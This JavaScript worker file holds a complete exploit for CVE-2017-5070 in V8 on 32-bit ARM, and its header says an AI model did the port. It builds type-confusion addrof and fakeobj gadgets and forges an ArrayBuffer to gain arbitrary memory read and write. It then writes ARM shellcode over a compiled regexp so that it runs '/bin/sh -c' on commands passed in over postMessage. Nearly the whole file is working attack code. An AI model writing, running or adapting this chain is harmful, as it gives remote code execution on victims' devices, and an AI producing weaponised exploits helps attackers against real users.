// the meat of the CVE-2017-5070 exploit lives in here
//
// Based on:
// https://issues.chromium.org/issues/40087661 (by Qixun Zhao, @S0rryMybad)
// https://projectzero.google/2021/01/in-wild-series-chrome-exploits.html
//
// 32-bit port done by Opus 4.8, sorry about the slop comments.
// The reliability is extremely high (I've never seen it fail!), and once
// bootstrapped it should be immune to gc etc.


'use strict';

var _cvt_f64 = new Float64Array(1);
var _cvt_u32 = new Uint32Array(_cvt_f64.buffer);
function u32x2_to_double(high, low) {
    _cvt_u32[0] = low;
    _cvt_u32[1] = high;
    return _cvt_f64[0];
}

function double_to_low32(x) {
    _cvt_f64[0] = x;
    return _cvt_u32[0];
}

function words_to_doubles(words, doubles) {
    for (var i = 0, j = 0; i < words.length; i += 2, j++) {
        doubles[j] = u32x2_to_double(words[i + 1], words[i]);
    }
}

// ---------------------------------------------------------------------------
// 32-bit object-layout constants (V8 5.8, kPointerSize == 4)
// ---------------------------------------------------------------------------

var kMapOffset         = 0;    // HeapObject
var kPropertiesOffset  = 4;    // JSReceiver
var kElementsOffset    = 8;    // JSObject
var kByteLengthOffset  = 12;   // JSArrayBuffer
var kBackingStoreOffset = 16;  // JSArrayBuffer
var kBitFieldOffset    = 20;   // JSArrayBuffer

var kFixedArrayDataOffset = 8; // FixedArray/FixedDoubleArray: map(4) + length(4)

// JSArrayBuffer::bit_field: IsExternal is bit 1. Setting it stops the GC from
// trying to free() our fabricated backing-store pointer.
var kIsExternal = 0x2;

var JS_ARRAY_BUFFER_TYPE = 0xc0;  // instance_type in this build

// A new-space array literal's element data sits this far past its (tagged)
// JSArray address: JSArray(0x10) + AllocationMemento(0x8) + FixedDoubleArray
// header(0x8) == 0x20.
var kNewSpaceElementDataDelta = 0x20;

var TAG_MASK = 0xfffffffe;  // clear the heap-object tag bit to untag a pointer

// ---------------------------------------------------------------------------
// Durable objects
//
// CFb's backing FixedDoubleArray is larger than kMaxRegularHeapObjectSize
// (~507 KB), so it is allocated in large-object space and is never relocated by
// the GC. The fake ArrayBuffer we build inside it therefore stays put.
// ---------------------------------------------------------------------------

var kDurableLength = 0x10000;        // 0x10000 doubles == 512 KB -> large-object space

var real_arraybuffer = new ArrayBuffer(0x20);  // donor of a real ArrayBuffer Map
var reference_holder = [{}];                   // one real slot to receive the durable reference
var leak_holder = [{}];                        // GC-safe addrof anchor: bootstrap repoints its
                                               // `elements` at a fake FixedArray carved into the
                                               // LO-pinned durable elements, so leak_holder[0]=obj
                                               // deposits obj's pointer into non-moving memory.


var addrof_array = [1.1, 2.2];
function addrof_gadget(local, obj) {
    var checkmaps = addrof_array[1];   // places CheckMaps(addrof_array)
    local[0] = obj;                    // local === addrof_array: double->tagged transition
    return addrof_array[0];            // eliminated check -> stale double read of the pointer
}

var fakeobj_array = [1.1, 2.2];
var fakeobj_dummy = {};
function fakeobj_gadget(local, raw_bits) {
    var checkmaps = fakeobj_array[1];
    local[0] = fakeobj_dummy;          // transition fakeobj_array to tagged
    fakeobj_array[0] = raw_bits;       // stale double store writes raw bits into the tagged slot
}

var warm_seed_double = [1.1, 2.2];   // packed FAST_DOUBLE_ELEMENTS
var warm_seed_tagged = [{}, {}];     // packed FAST_ELEMENTS

// ---------------------------------------------------------------------------
// Durable primitive handles, populated by bootstrap().
// ---------------------------------------------------------------------------

class Sploit {
  warmup() {
    this.re = /a(.)c/;

    this.durable_container = new Array(kDurableLength);
    for (var i = 0; i < kDurableLength; i++) {
      this.durable_container[i] = 1.1;
    }

    for (var i = 0; i < 20000; i++) {
      addrof_gadget(warm_seed_double.slice(), {})
      fakeobj_gadget(warm_seed_double.slice(), 3.14)
    }

    return "objects allocated, JIT warmed"
  }

  bootstrap_rw() {
    // Small new-space container holding a forged Map (words 0..11) and a forged
    // JSArrayBuffer (words 12..17) back to back in its element data.
    var nop = 0xdaba0000;
    var forged = [
      // forged Map
      nop,         // 0  meta-map (not dereferenced by the DataView type-check)
      0x1f000008,  // 1  instance_sizes (instance_size, visitor_id)
      0x000900c0,  // 2  instance_type = 0xc0 (JS_ARRAY_BUFFER_TYPE) | bit_field2
      0x082003ff,  // 3  bit_field3
      nop,         // 4  prototype          (patched below)
      nop,         // 5  constructor        (patched below)
      0, 0, 0, 0, 0, 0,
      // forged JSArrayBuffer
      nop,         // 12 map                (patched below)
      nop,         // 13 properties         (patched below)
      nop,         // 14 elements           (patched below)
      0x8000,      // 15 byte_length = Smi(0x4000)
      0x12345678,  // 16 backing_store
      0x4          // 17 bit_field
    ];
    var container = [1.1, 1.1, 1.1, 1.1, 1.1, 1.1, 1.1, 1.1, 1.1];  // 18 words
    words_to_doubles(forged, container);

    // --- Trigger 1: bug-addrof the container ---------------------------------
    var container_jsarray = double_to_low32(addrof_gadget(addrof_array, container));
    // A non-confused addrof returns the object itself (-> low32 == 0) or a NaN
    // double, never a live tagged pointer.
    if ((container_jsarray & 1) !== 1 || container_jsarray < 0x10000) {
      throw new Error('Trigger 1 (addrof) did not confuse: leak=0x' + (container_jsarray >>> 0).toString(16) + ' - patched?');
    }
    var element_data = container_jsarray + kNewSpaceElementDataDelta;  // tagged
    var forged_map_addr = element_data;         // forged Map starts at word 0
    var forged_ab_addr = element_data + 12 * 4; // forged JSArrayBuffer starts at word 12

    // Point the forged JSArrayBuffer's object fields at the forged Map, then
    // re-lay the bytes into the container.
    forged[12] = forged_map_addr;
    forged[13] = forged_map_addr;
    forged[14] = forged_map_addr;
    words_to_doubles(forged, container);

    // --- Trigger 2: bug-fakeobj a reference to the forged JSArrayBuffer -------
    fakeobj_gadget(fakeobj_array, u32x2_to_double(0x0, forged_ab_addr));
    var boot_arraybuffer = fakeobj_array[0];

    var boot_dataview;
    try {
      boot_dataview = new DataView(boot_arraybuffer, 0, 0x4000);
    } catch (e) {
      throw new Error('Trigger 2 (fakeobj) did not yield an ArrayBuffer: ' + e);
    }

    // Bootstrap arbitrary read/write: steer the forged backing_store word (in
    // the container's own element data, which we write as a plain JS array) and
    // use the real DataView over it.
    function boot_read32(addr) {
      container[8] = u32x2_to_double(kIsExternal, addr);  // element 8 == [backing_store, bit_field]
      return boot_dataview.getUint32(0, true);
    }
    function boot_write32(addr, value) {
      container[8] = u32x2_to_double(kIsExternal, addr);
      boot_dataview.setUint32(0, value, true);
    }

    // DataView-based addrof (no bug): give the container a named property, then
    // read the property store's first slot back.
    var container_untagged = container_jsarray - 1;
    function boot_addrof(obj) {
      container.leak_slot = obj;
      var properties = boot_read32(container_untagged + kPropertiesOffset) & TAG_MASK;
      return boot_read32(properties + kFixedArrayDataOffset);
    }

    // Learn a real ArrayBuffer Map and the shared empty FixedArray.
    var real_ab = boot_addrof(real_arraybuffer) & TAG_MASK;
    var real_map = boot_read32(real_ab + kMapOffset);
    var empty_fixed_array = boot_read32(real_ab + kPropertiesOffset);
    // A real ArrayBuffer Map describes ArrayBuffers: its instance_type is 0xc0.
    if ((boot_read32((real_map & TAG_MASK) + 8) & 0xff) !== JS_ARRAY_BUFFER_TYPE) {
        fail('ArrayBuffer Map derivation failed: map=0x' + (real_map >>> 0).toString(16));
    }

    // Give the throwaway bootstrap buffer a GC-safe shape too: it is still
    // reachable through the fakeobj gadget, so GC will traverse it.
    forged[12] = real_map;
    forged[13] = empty_fixed_array;
    forged[14] = empty_fixed_array;
    words_to_doubles(forged, container);

    // Locate the durable container's large-object-space element data.
    var durable_jsarray = boot_addrof(this.durable_container) & TAG_MASK;
    var durable_elements = boot_read32(durable_jsarray + kElementsOffset) & TAG_MASK;
    this.durable_fakeab_element0 = durable_elements + kFixedArrayDataOffset;  // untagged
    var durable_ab_tagged = this.durable_fakeab_element0 + 1;

    // Build the durable fake ArrayBuffer at the start of the durable container's
    // element data, using ordinary JS writes (two 32-bit words per double).
    this.durable_container[0] = u32x2_to_double(empty_fixed_array, real_map);   // map, properties
    this.durable_container[1] = u32x2_to_double(0x1000 << 1, empty_fixed_array);// elements, byte_length Smi(0x1000)
    this.durable_container[2] = u32x2_to_double(kIsExternal, 0x12345678);       // backing_store, bit_field
    this.durable_container[3] = 0.0;  // ArrayBuffer internal fields (bytes 24..31) are
                                 // traversed by mark-compact -> keep them Smi 0

    if (boot_read32(this.durable_fakeab_element0 + kMapOffset) !== real_map) {
      throw new Error('self-check failed (CF relocated mid-bootstrap?)');
    }

    // Plant a real reference to it: write the tagged pointer into a real array's
    // element slot via the bootstrap write primitive (fakeobj via write).
    var holder_jsarray = boot_addrof(reference_holder) & TAG_MASK;
    var holder_elements = boot_read32(holder_jsarray + kElementsOffset) & TAG_MASK;
    boot_write32(holder_elements + kFixedArrayDataOffset, durable_ab_tagged);

    // GC-safe addrof anchor. Carve a fake FixedArray (capacity 16) into the
    // LO-pinned durable element data and repoint leak_holder's `elements` at it.
    // Thereafter leak_holder[0] = obj stores obj's tagged pointer into
    // leak_slot_addr - a fixed offset inside non-moving memory - with no map
    // transition and no movable backing store, so the address we read back is
    // never invalidated by a GC (this is what the old container-header addrof,
    // which cached a movable JSArray address, could not guarantee).
    var fixed_array_map = boot_read32((empty_fixed_array & TAG_MASK) + kMapOffset);
    var leak_fa = this.durable_fakeab_element0 + 0x800;        // untagged fake FixedArray base
    boot_write32(leak_fa + kMapOffset, fixed_array_map);
    boot_write32(leak_fa + 4, 16 << 1);                   // FixedArray length = Smi(16)
    for (var s = 0; s < 16; s++) boot_write32(leak_fa + kFixedArrayDataOffset + s * 4, 0);
    this.leak_slot_addr = leak_fa + kFixedArrayDataOffset;     // slot 0, stable
    var leak_holder_jsarray = boot_addrof(leak_holder) & TAG_MASK;
    boot_write32(leak_holder_jsarray + kElementsOffset, leak_fa + 1);  // tagged fake FixedArray

    this.durable_dataview = new DataView(reference_holder[0], 0, 0x1000);

    // Drop the gadget's reference to the (forged-layout) bootstrap buffer; the
    // rest of the bootstrap state is local and becomes unreachable on return.
    fakeobj_array[0] = 1.1;

    return "bootstrapped durable R/W/addrof"
  }

  addrof(obj) {
      leak_holder[0] = obj;            // VM writes obj's pointer into the pinned fake-FixedArray slot
      return this.read32(this.leak_slot_addr);   // read it back from non-moving memory (GC-safe)
  }

  read32(addr) {
      this.durable_container[2] = u32x2_to_double(kIsExternal, addr);
      return this.durable_dataview.getUint32(0, true);
  }

  write32(addr, value) {
      this.durable_container[2] = u32x2_to_double(kIsExternal, addr);
      this.durable_dataview.setUint32(0, value, true);
  }

  setup_shellcode() {
    var JSRegExp_kDataOffset        = 12;       // JSObject::kHeaderSize
    var kIrregexpLatin1CodeByte     = kFixedArrayDataOffset + 3 * 4;  // data[kDataIndex]
    var Code_kHeaderSize            = 0x40;     // RoundUp(kHeaderPaddingStart, kCodeAlignment=32)
    // Build the static strings + argv array in a free slice of the durable
    // container. Its address is already known (no addrof needed). These are raw
    // C pointers, not tagged heap pointers.
    var BASE = this.durable_fakeab_element0 + 0x2000;
    this.write32(BASE +  0, 0x6e69622f);   // "/bin"
    this.write32(BASE +  4, 0x0068732f);   // "/sh\0"   => "/bin/sh\0" ; argv[0]="sh" is BASE+5
    this.write32(BASE +  8, 0x0000632d);   // "-c\0"
    this.write32(BASE + 16, BASE + 5);     // argv[0] = "sh"
    this.write32(BASE + 20, BASE + 8);     // argv[1] = "-c"
    this.write32(BASE + 24, 0);            // argv[2] = <subject ptr>, written by the shellcode (r2)
    this.write32(BASE + 28, 0);            // argv[3] = NULL

    // fork + execve("/bin/sh", {"sh","-c", <subject>, NULL}, NULL), then wait4 in
    // the parent so .exec() blocks until the child finishes, and returns to JS.
    // Assembled from:
    //   push{r7,lr}; r0=BASE; argv[2]=r2; fork; if(pid!=0) goto parent;
    //   r0=BASE("/bin/sh"); r1=BASE+16(argv); r2=0; execve; exit
    //   parent: wait4(pid, 0, 0, 0); r0=0; return
    var shellcode = [
        0xe92d4080,  // push {r7, lr}
        0xe59f0048,  // ldr  r0, base
        0xe5802018,  // str  r2, [r0, #24]
        0xe3a07002,  // mov  r7, #2
        0xef000000,  // svc  #0
        0xe3500000,  // cmp  r0, #0
        0x1a000006,  // bne  parent
        0xe59f0030,  // ldr  r0, base
        0xe2801010,  // add  r1, r0, #16
        0xe3a02000,  // mov  r2, #0
        0xe3a0700b,  // mov  r7, #11
        0xef000000,  // svc  #0
        0xe3a07001,  // mov  r7, #1
        0xef000000,  // svc  #0
        0xe3a01000,  // parent: mov r1, #0
        0xe3a02000,  // mov  r2, #0
        0xe3a03000,  // mov  r3, #0
        0xe3a07072,  // mov  r7, #114
        0xef000000,  // svc  #0
        0xe3a00000,  // mov  r0, #0
        0xe8bd8080,  // pop  {r7, pc}
        BASE         // base: .word BASE
    ];

    this.re.exec('zazcz');                 // compile the Latin1 Irregexp code
    var re_addr = this.addrof(this.re) & TAG_MASK;
    var re_data = this.read32(re_addr + JSRegExp_kDataOffset) & TAG_MASK;
    // Must be an IRREGEXP regexp (compiled to native code), not an ATOM string match.
    if (this.read32(re_data + kFixedArrayDataOffset) !== (2 << 1)) {  // data[kTagIndex] == Smi(IRREGEXP=2)
        throw new Error('regexp is not IRREGEXP - no native code to hijack');
    }
    var code_slot = this.read32(re_data + kIrregexpLatin1CodeByte);
    if ((code_slot & 1) !== 1) {  // a compiled Code object is a tagged HeapObject, not a Smi
        throw new Error('Latin1 regexp code not compiled: slot=0x' + (code_slot >>> 0).toString(16));
    }
    var code_obj = code_slot & TAG_MASK;
    var isize = this.read32(code_obj + 32);  // Code::kInstructionSizeOffset
    if (isize < 0x40 || isize > 0x100000) {
        throw new Error('Code instruction_size looks wrong: ' + isize);
    }
    if (shellcode.length * 4 > isize) {  // never overrun the Code object into its neighbour
        throw new Error('shellcode (' + (shellcode.length * 4) + ' B) exceeds instruction_size (' + isize + ' B)');
    }
    var instr = code_obj + Code_kHeaderSize;
    for (var i = 0; i < shellcode.length; i++) {
        this.write32(instr + i * 4, shellcode[i]);
    }
    return "setup shellcode"
  }

  system (cmd) {
    this.re.exec(cmd  + '\0');
  }
}


// boring postMessage RPC setup

const api = new Sploit();

self.onmessage = function (e) {
  const { id, method, args } = e.data;
  Promise.resolve()
    .then(() => {
      if (method === 'constructor' || typeof api[method] !== 'function') {
        throw new Error('No such method: ' + method);
      }
      return api[method].apply(api, args);
    })
    .then(
      result => self.postMessage({ id, result }),
      err => self.postMessage({ id, error: { message: err.message, stack: err.stack } })
    );
};
